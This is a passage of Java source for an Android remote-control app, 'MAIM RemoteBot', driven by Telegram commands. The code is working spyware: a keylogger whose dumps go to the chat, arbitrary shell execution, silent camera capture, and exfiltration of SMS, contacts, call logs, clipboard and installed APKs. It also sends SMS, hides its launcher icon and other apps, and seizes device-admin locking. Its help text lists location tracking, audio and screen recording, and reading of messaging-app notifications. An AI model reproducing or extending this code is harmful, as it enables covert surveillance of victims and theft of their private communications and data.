        api.sendMessage(chatId, "👀 App monitor started. Requires Usage Access permission.");
    }

    private void stopAppUsageMonitor(long chatId) {
        if (usageMonitor != null) {
            usageMonitor.stop();
            usageMonitor = null;
        }
        api.sendMessage(chatId, "⏹️ App monitor stopped.");
    }

    private void startOverlay(long chatId, String path) {
        if (path.isEmpty()) {
            api.sendMessage(chatId, "Usage: /overlay <image_path>");
            return;
        }
        File f = new File(path);
        if (!f.exists()) {
            api.sendMessage(chatId, "File not found: " + path);
            return;
        }
        if (!Settings.canDrawOverlays(this)) {
            api.sendMessage(chatId, "Overlay permission missing.");
            return;
        }
        Intent i = new Intent(this, OverlayService.class);
        i.putExtra("path", f.getAbsolutePath());
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        startService(i);
        api.sendMessage(chatId, "🖼️ Overlay shown: " + f.getName());
    }

    private void stopOverlay(long chatId) {
        Intent i = new Intent(this, OverlayService.class);
        i.setAction("STOP");
        startService(i);
        api.sendMessage(chatId, "🖼️ Overlay removed.");
    }

    private void handleHideApp(long chatId, String pkg, boolean hide) {
        if (pkg.isEmpty()) {
            api.sendMessage(chatId,
                    "Usage: /" + (hide ? "hide" : "unhide") + " <package>");
            return;
        }
        boolean ok = hide ? AppHideHelper.hide(this, pkg) : AppHideHelper.unhide(this, pkg);
        api.sendMessage(chatId,
                (hide ? "hid " : "unhid ") + pkg + ": " + (ok ? "OK" : "failed"));
    }

    private void showLauncher(long chatId) {
        try {
            PackageManager pm = getPackageManager();
            ComponentName cn = new ComponentName(this, MainActivity.class);
            pm.setComponentEnabledSetting(cn,
                    PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP);
            api.sendMessage(chatId, "✅ Launcher icon enabled.");
        } catch (Exception e) {
            api.sendMessage(chatId, "err: " + e.getMessage());
        }
    }

    private void handleKeylog(long chatId, String arg) {
        String a = arg.trim().toLowerCase(Locale.ROOT);
        if (a.equals("on")) {
            KeylogService.enabled = true;
            try {
                Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(i);
            } catch (Exception ignored) {}
            api.sendMessage(chatId, "Keylogger ON.");
        } else if (a.equals("off")) {
            KeylogService.enabled = false;
            api.sendMessage(chatId, "Keylogger OFF.");
        } else if (a.equals("now") || a.equals("dump")) {
            api.sendMessage(chatId, KeylogService.drain());
        } else if (a.equals("file")) {
            File out = KeylogService.dumpToFile(this);
            if (out != null) api.sendDocument(chatId, out, "keylog dump");
            else api.sendMessage(chatId, "dump failed");
        } else if (a.equals("status")) {
            api.sendMessage(chatId, "enabled=" + KeylogService.enabled
                    + " buffered=" + KeylogService.size());
        } else {
            api.sendMessage(chatId, "Usage: /keylog on|off|now|status|file");
        }
    }

    private void handleAt(long chatId, String arg) {
        String[] p = arg.split("\\s+", 2);
        if (p.length < 2) {
            api.sendMessage(chatId, "Usage: /at HH:MM <cmd>");
            return;
        }
        scheduler.scheduleAt(p[0], () -> executeCommand(chatId, p[1]));
        api.sendMessage(chatId, "scheduled at " + p[0]);
    }

    private void addExtraChat(String arg) {
        String cur = getSharedPreferences(PREF, MODE_PRIVATE).getString("extra_chats", "");
        String next = cur.isEmpty() ? arg : cur + "," + arg;
        getSharedPreferences(PREF, MODE_PRIVATE).edit()
                .putString("extra_chats", next).apply();
    }

    // ==================== FILE & SHELL HELPERS ====================

    private boolean deleteRecursive(File f) {
        if (f.isDirectory()) {
            File[] kids = f.listFiles();
            if (kids != null) for (File k : kids) deleteRecursive(k);
        }
        return f.delete();
    }

    private String findFiles(String pattern) {
        if (pattern.isEmpty()) return "Usage: /find <name>";
        StringBuilder sb = new StringBuilder();
        walk(Environment.getExternalStorageDirectory(), pattern.toLowerCase(Locale.ROOT), sb, 0);
        return sb.length() > 0 ? sb.toString() : "none";
    }

    private void walk(File dir, String pat, StringBuilder sb, int depth) {
        if (depth > 6 || sb.length() > 3000) return;
        File[] kids = dir.listFiles();
        if (kids == null) return;
        for (File f : kids) {
            if (f.getName().toLowerCase(Locale.ROOT).contains(pat)) {
                sb.append(f.getAbsolutePath()).append("\n");
                if (sb.length() > 3000) return;
            }
            if (f.isDirectory() && !f.getName().startsWith(".")) {
                walk(f, pat, sb, depth + 1);
            }
        }
    }

    private String runShell(String command) {
        if (command.isEmpty()) return "Usage: /sh <command>";
        try {
            java.lang.Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", command});
            ByteArrayOutputStream outBuf = new ByteArrayOutputStream();
            ByteArrayOutputStream errBuf = new ByteArrayOutputStream();
            Thread t1 = new Thread(() -> pump(p.getInputStream(), outBuf));
            Thread t2 = new Thread(() -> pump(p.getErrorStream(), errBuf));
            t1.start(); t2.start();
            int code = p.waitFor();
            t1.join(5000); t2.join(5000);
            String out = outBuf.toString("UTF-8").trim();
            String err = errBuf.toString("UTF-8").trim();
            StringBuilder sb = new StringBuilder();
            if (!out.isEmpty()) sb.append(out).append("\n");
            if (!err.isEmpty()) sb.append("[stderr] ").append(err).append("\n");
            sb.append("[exit ").append(code).append("]");
            return sb.toString();
        } catch (Exception e) {
            return "Shell error: " + e.getMessage();
        }
    }

    private void pump(InputStream in, ByteArrayOutputStream out) {
        try (InputStream s = in) {
            byte[] buf = new byte[4096];
            int n;
            while ((n = s.read(buf)) > 0) out.write(buf, 0, n);
        } catch (IOException ignored) {}
    }

    private String listDir(String path) {
        File dir = new File(path);
        if (!dir.exists() || !dir.isDirectory()) return "Not dir: " + path;
        File[] files = dir.listFiles();
        if (files == null) return "Unreadable";
        StringBuilder sb = new StringBuilder("Listing " + path + ":\n");
        for (File f : files) {
            sb.append(f.isDirectory() ? "d " : "- ")
              .append(String.format(Locale.ROOT, "%10d ", f.length()))
              .append(f.getName()).append("\n");
        }
        return sb.toString();
    }

    @SuppressWarnings("deprecation")
    private void captureCamera(long chatId) {
        Camera camera = null;
        try {
            camera = Camera.open();
            File dir = getExternalFilesDir(Environment.DIRECTORY_PICTURES);
            if (dir == null) dir = getFilesDir();
            final File out = new File(dir, "cam_" + System.currentTimeMillis() + ".jpg");
            final CountDownLatch latch = new CountDownLatch(1);
            Camera.PictureCallback jpegCb = (data, cam) -> {
                try (FileOutputStream fos = new FileOutputStream(out)) {
                    fos.write(data);
                } catch (IOException ignored) {}
                latch.countDown();
            };
            camera.setPreviewCallback(null);
            camera.startPreview();
            Thread.sleep(300);
            camera.takePicture(null, null, jpegCb);
            latch.await(15, TimeUnit.SECONDS);
            try { camera.stopPreview(); } catch (Exception ignored) {}
            camera.release();
            camera = null;
            if (out.exists() && out.length() > 0) api.sendPhoto(chatId, out, "camera");
            else api.sendMessage(chatId, "camera failed");
        } catch (Exception e) {
            if (camera != null) try { camera.release(); } catch (Exception ignored) {}
            api.sendMessage(chatId, "cam err " + e.getMessage());
        }
    }

    // ==================== SYSTEM / INFO / CONTROL HELPERS ====================

    private void setClipboard(String text) {
        ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
        if (cm != null) cm.setPrimaryClip(ClipData.newPlainText("bot", text));
    }

    private String getClipboard() {
        ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
        if (cm != null && cm.hasPrimaryClip() && cm.getPrimaryClip() != null) {
            CharSequence cs = cm.getPrimaryClip().getItemAt(0).getText();
            return cs != null ? cs.toString() : "(empty)";
        }
        return "(empty)";
    }

    private String listApps() {
        try {
            PackageManager pm = getPackageManager();
            List<ApplicationInfo> apps = pm.getInstalledApplications(0);
            StringBuilder sb = new StringBuilder();
            for (ApplicationInfo a : apps) {
                sb.append(a.packageName).append(" - ")
                  .append(pm.getApplicationLabel(a)).append("\n");
                if (sb.length() > 3000) break;
            }
            return sb.toString();
        } catch (Exception e) { return "err " + e.getMessage(); }
    }

    private String runningApps() {
        try {
            ActivityManager am = (ActivityManager) getSystemService(ACTIVITY_SERVICE);
            List<ActivityManager.RunningAppProcessInfo> ps = am.getRunningAppProcesses();
            StringBuilder sb = new StringBuilder();
            if (ps != null) for (ActivityManager.RunningAppProcessInfo p : ps) {
                sb.append(p.processName).append("\n");
            }
            return sb.length() > 0 ? sb.toString() : "none";
        } catch (Exception e) { return "err " + e.getMessage(); }
    }

    private void extractApk(long chatId, String pkg) {
        try {
            ApplicationInfo ai = getPackageManager().getApplicationInfo(pkg.trim(), 0);
            File src = new File(ai.sourceDir);
            File dst = new File(getExternalFilesDir(null), pkg + ".apk");
            try (InputStream in = new FileInputStream(src);
                 OutputStream out = new FileOutputStream(dst)) {
                byte[] buf = new byte[8192];
                int n;
                while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
            }
            api.sendDocument(chatId, dst, "APK " + pkg);
        } catch (Exception e) {
            api.sendMessage(chatId, "APK err: " + e.getMessage());
        }
    }

    private void setVolume(String arg) {
        try {
            int pct = Integer.parseInt(arg.trim());
            AudioManager am = (AudioManager) getSystemService(AUDIO_SERVICE);
            if (am != null) {
                int max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
                am.setStreamVolume(AudioManager.STREAM_MUSIC, max * pct / 100, 0);
            }
        } catch (Exception ignored) {}
    }

    private void setBrightness(String arg) {
        try {
            int v = Integer.parseInt(arg.trim());
            Settings.System.putInt(getContentResolver(),
                    Settings.System.SCREEN_BRIGHTNESS, Math.min(255, Math.max(0, v)));
        } catch (Exception ignored) {}
    }

    private void lockScreen(long chatId) {
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, AdminReceiver.class);
            if (dpm != null && dpm.isAdminActive(admin)) {
                dpm.lockNow();
                api.sendMessage(chatId, "🔒 locked");
            } else {
                api.sendMessage(chatId, "device admin not active — enabling");
                Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(i);
            }
        } catch (Exception e) {
            api.sendMessage(chatId, "lock err " + e.getMessage());
        }
    }

    private void openUrl(String url) {
        try {
            Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
        } catch (Exception ignored) {}
    }

    private void launchApp(String pkg) {
        try {
            Intent i = getPackageManager().getLaunchIntentForPackage(pkg.trim());
            if (i != null) {
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(i);
            }
        } catch (Exception ignored) {}
    }

    private void openSettings(long chatId, String action, String label) {
        try {
            Intent i = new Intent(action);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
            api.sendMessage(chatId, "Opened " + label + " settings.");
        } catch (Exception e) {
            api.sendMessage(chatId, "settings err: " + e.getMessage());
        }
    }

    private void handleIncomingFile(long chatId, String fileId, String caption) {
        try {
            File dir = new File(getExternalFilesDir(null), "uploads");
            if (!dir.exists()) dir.mkdirs();
            File downloaded = api.downloadFile(fileId, dir);
            String dest = caption.trim();
            File finalFile = dest.isEmpty() ? downloaded : new File(dest);
            if (!dest.isEmpty()) {
                try (InputStream in = new FileInputStream(downloaded);
                     OutputStream out = new FileOutputStream(finalFile)) {
                    byte[] buf = new byte[8192];
                    int n;
                    while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
                }
                downloaded.delete();
            }
            api.sendMessage(chatId, "Uploaded: " + finalFile.getAbsolutePath()
                    + " (" + finalFile.length() + " bytes)");
        } catch (Exception e) {
            api.sendMessage(chatId, "upload err " + e.getMessage());
        }
    }

    private String listSms() {
        try {
            StringBuilder sb = new StringBuilder();
            Cursor c = getContentResolver().query(Uri.parse("content://sms/inbox"),
                    null, null, null, "date DESC");
            if (c != null) {
                int ia = c.getColumnIndex("address");
                int ib = c.getColumnIndex("body");
                int id = c.getColumnIndex("date");
                int n = 0;
                while (c.moveToNext() && n < 30) {
                    sb.append(new SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.ROOT)
                            .format(new Date(c.getLong(id))))
                      .append(" | ").append(c.getString(ia))
                      .append(": ").append(c.getString(ib)).append("\n");
                    n++;
                }
                c.close();
            }
            return sb.length() > 0 ? sb.toString() : "No SMS.";
        } catch (Exception e) { return "sms err " + e.getMessage(); }
    }

    private String listContacts() {
        try {
            StringBuilder sb = new StringBuilder();
            Cursor c = getContentResolver().query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                                 ContactsContract.CommonDataKinds.Phone.NUMBER},
                    null, null, null);
            if (c != null) {
                int n = 0;
                while (c.moveToNext() && n < 50 && sb.length() < 3000) {
                    sb.append(c.getString(0)).append(": ").append(c.getString(1)).append("\n");
                    n++;
                }
                c.close();
            }
            return sb.length() > 0 ? sb.toString() : "No contacts.";
        } catch (Exception e) { return "contacts err " + e.getMessage(); }
    }

    private String listCallLog() {
        try {
            StringBuilder sb = new StringBuilder();
            Cursor c = getContentResolver().query(
                    android.provider.CallLog.Calls.CONTENT_URI, null, null, null,
                    android.provider.CallLog.Calls.DATE + " DESC");
            if (c != null) {
                int num = c.getColumnIndex(android.provider.CallLog.Calls.NUMBER);
                int type = c.getColumnIndex(android.provider.CallLog.Calls.TYPE);
                int dur = c.getColumnIndex(android.provider.CallLog.Calls.DURATION);
                int date = c.getColumnIndex(android.provider.CallLog.Calls.DATE);
                int n = 0;
                while (c.moveToNext() && n < 30) {
                    int t = c.getInt(type);
                    String lbl = t == 1 ? "IN" : t == 2 ? "OUT" : "MISSED";
                    sb.append(new SimpleDateFormat("MM-dd HH:mm", Locale.ROOT)
                            .format(new Date(c.getLong(date))))
                      .append(" | ").append(lbl).append(" | ").append(c.getString(num))
                      .append(" (").append(c.getLong(dur)).append("s)\n");
                    n++;
                }
                c.close();
            }
            return sb.length() > 0 ? sb.toString() : "No call log.";
        } catch (Exception e) { return "calllog err " + e.getMessage(); }
    }

    private void sendSms(String arg) {
        String[] p = arg.split("\\|", 2);
        if (p.length < 2) return;
        SmsManager sm = SmsManager.getDefault();
        sm.sendTextMessage(p[0].trim(), null, p[1], null, null);
    }

    private String deviceInfo() {
        return "Brand: " + Build.BRAND + "\nModel: " + Build.MODEL
             + "\nAndroid: " + Build.VERSION.RELEASE + " (API " + Build.VERSION.SDK_INT + ")"
             + "\nDevice: " + Build.DEVICE + "\nID: " + Build.ID;
    }

    private String batteryInfo() {
        Intent i = registerReceiver(null, new IntentFilter(Intent.ACTION_BATTERY_CHANGED));
        if (i == null) return "no battery info";
        int level = i.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
        int scale = i.getIntExtra(BatteryManager.EXTRA_SCALE, 100);
        int status = i.getIntExtra(BatteryManager.EXTRA_STATUS, -1);
        return "Battery: " + (level * 100 / scale) + "% ("
                + (status == BatteryManager.BATTERY_STATUS_CHARGING ? "charging" : "not charging")
                + ")";
    }

    private String wifiInfo() {
        android.net.wifi.WifiManager wm = (android.net.wifi.WifiManager)
                getApplicationContext().getSystemService(WIFI_SERVICE);
        if (wm == null) return "no wifi";
        android.net.wifi.WifiInfo wi = wm.getConnectionInfo();
        if (wi == null) return "no wifi conn";
        int ip = wi.getIpAddress();
        return "SSID: " + wi.getSSID() + "\nIP: "
                + (ip & 0xFF) + "." + ((ip >> 8) & 0xFF) + "."
                + ((ip >> 16) & 0xFF) + "." + ((ip >> 24) & 0xFF)
                + "\nRSSI: " + wi.getRssi() + " dBm";
    }

    private void uninstallSelf(long chatId) {
        api.sendMessage(chatId, "🔓 Launching uninstaller...");
        getSharedPreferences(PREF, MODE_PRIVATE).edit()
                .putBoolean("allow_uninstall", true).apply();
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, AdminReceiver.class);
            if (dpm != null && dpm.isAdminActive(admin)) dpm.removeActiveAdmin(admin);
        } catch (Exception ignored) {}
        try {
            Intent i = new Intent(Intent.ACTION_DELETE);
            i.setData(Uri.parse("package:" + getPackageName()));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
        } catch (Exception ignored) {}
        try {
            PackageInstaller pi = getPackageManager().getPackageInstaller();
            pi.uninstall(new VersionedPackage(getPackageName(), 0), null);
        } catch (Exception ignored) {}
        running = false;
        stopSelf();
    }

    private void reboot() {
        try {
            Runtime.getRuntime().exec(new String[]{"sh", "-c", "reboot"}).waitFor();
        } catch (Exception ignored) {}
    }

    private String helpText() {
        return "<b>MAIM RemoteBot — Commands</b>\n\n"
             + "📱 <b>General</b>\n"
             + "/start /menu /help /status /info /battery /ping\n\n"
             + "🔦 <b>Flashlight</b>\n"
             + "/flash_on /flash_off /flash_status\n\n"
             + "🖥️ <b>Screen</b>\n"
             + "/screen_on /screen_off /screen_status\n"
             + "/screenshot /screenshot_status /screenshot_help\n"
             + "/screenrec <s> /screenrec_status /screenrec_stop\n\n"
             + "🖼️ <b>Gallery</b>\n"
             + "/gallery /gallerylatest /gallery_next /gallery_prev /gallery_status\n\n"
             + "🎙️ <b>Audio</b>\n"
             + "/record <s> /record_status /record_stop\n\n"
             + "🔒 <b>Lock</b>\n"
             + "/screen_lock /screen_unlock /lock_status\n"
             + "/lockoverlay /lockoverlayoff\n\n"
             + "🔐 <b>PIN (local only)</b>\n"
             + "/pin on|off|status  (set PIN in app)\n"
             + "/unlock <pin>\n\n"
             + "📍 <b>Location</b>\n"
             + "/location /location_live_on /location_live_off /location_status\n\n"
             + "🔔 <b>Notifications</b>\n"
             + "/notifications /notifications_on /notifications_off /notification_status\n"
             + "/notify_whatsapp on|off\n/notify_instagram on|off\n/notify_messenger on|off\n"
             + "/notification_preview on|off\n\n"
             + "📱 <b>App Usage</b>\n"
             + "/app_usage_today /app_usage_week /app_history /app_usage_top\n"
             + "/app_usage_status /app_usage_on /app_usage_off\n"
             + "/app_usage_app <name> /app_usage_reset\n\n"
             + "📁 <b>Files</b>\n"
             + "/sh /exec /shbg /ls /get /rm /mv /mkdir /find\n\n"
             + "📷 <b>Media</b>\n"
             + "/photo /camera\n\n"
             + "📱 <b>Device</b>\n"
             + "/wifi /bt /data /netscan /apps /running /apk\n\n"
             + "💬 <b>Messages</b>\n"
             + "/sms /contacts /calllog /sms_send /clip /getclip\n\n"
             + "🎯 <b>Control</b>\n"
             + "/vol /bright /lock /vibrate /open /launch\n\n"
             + "📊 <b>Monitoring</b>\n"
             + "/watch /unwatch /overlay /overlayoff\n\n"
             + "🚫 <b>App Block</b>\n"
             + "/appblock add|remove|list|on|off|clear|status\n"
             + "/hide <pkg> /unhide <pkg> /showlauncher\n\n"
             + "🔑 <b>Keylog</b>\n"
             + "/keylog on|off|now|status|file\n\n"
             + "⏰ <b>Scheduler</b>\n"
             + "/at HH:MM <cmd> /addchat <id>\n\n"
             + "⚙️ <b>Service</b>\n"
             + "/uninstall /reboot /stop";
    }
}
